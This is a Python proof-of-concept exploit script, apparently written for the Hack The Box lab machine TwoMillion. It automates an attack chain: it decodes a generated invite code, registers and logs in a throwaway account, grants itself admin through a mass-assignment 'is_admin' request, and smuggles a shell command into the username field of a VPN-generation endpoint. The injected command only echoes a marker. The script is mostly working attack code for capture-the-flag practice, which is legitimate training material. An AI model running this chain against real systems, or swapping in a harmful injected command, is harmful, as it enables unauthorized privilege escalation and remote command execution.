#!/usr/bin/env python3
"""Authorized-lab PoC for HTB TwoMillion: invite -> admin -> injection marker."""
import argparse
import base64
import http.cookiejar
import json
import random
import urllib.parse
import urllib.request

MARKER = "POC_MARKER_2MILLION"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    args = ap.parse_args()
    base = f"http://{args.target}"
    cj = http.cookiejar.CookieJar()
    op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

    def post(path, data, headers=None):
        body = urllib.parse.urlencode(data).encode() if isinstance(data, dict) else data
        req = urllib.request.Request(base + path, data=body, headers=headers or {})
        with op.open(req, timeout=20) as r:
            return r.read().decode(errors="replace")

    raw = post("/api/v1/invite/generate", b"", {"Content-Type": "application/json"})
    code = base64.b64decode(json.loads(raw)["data"]["code"]).decode()
    print("[*] Invite code:", code)

    user = "labop" + str(random.randint(1000, 9999))
    email = user + "@example.com"
    post("/api/v1/user/register", {
        "code": code, "username": user, "email": email,
        "password": "LabPentest!2026x", "password_confirmation": "LabPentest!2026x",
    })
    print("[+] Registered", user)

    post("/api/v1/user/login", {"email": email, "password": "LabPentest!2026x"})
    print("[+] Authenticated as", email)

    body = json.dumps({"email": email, "is_admin": 1}).encode()
    print("[+] is_admin response:", post("/api/v1/admin/settings/update", body,
                                          {"Content-Type": "application/json"}).strip())
    print("[+] admin/auth:", post("/api/v1/admin/auth", b"").strip())

    payload = json.dumps({"username": f"lab;echo {MARKER}"}).encode()
    out = post("/api/v1/admin/vpn/generate", payload, {"Content-Type": "application/json"})
    print("[+] command injection marker:", "FOUND" if MARKER in out else "not found")


if __name__ == "__main__":
    main()
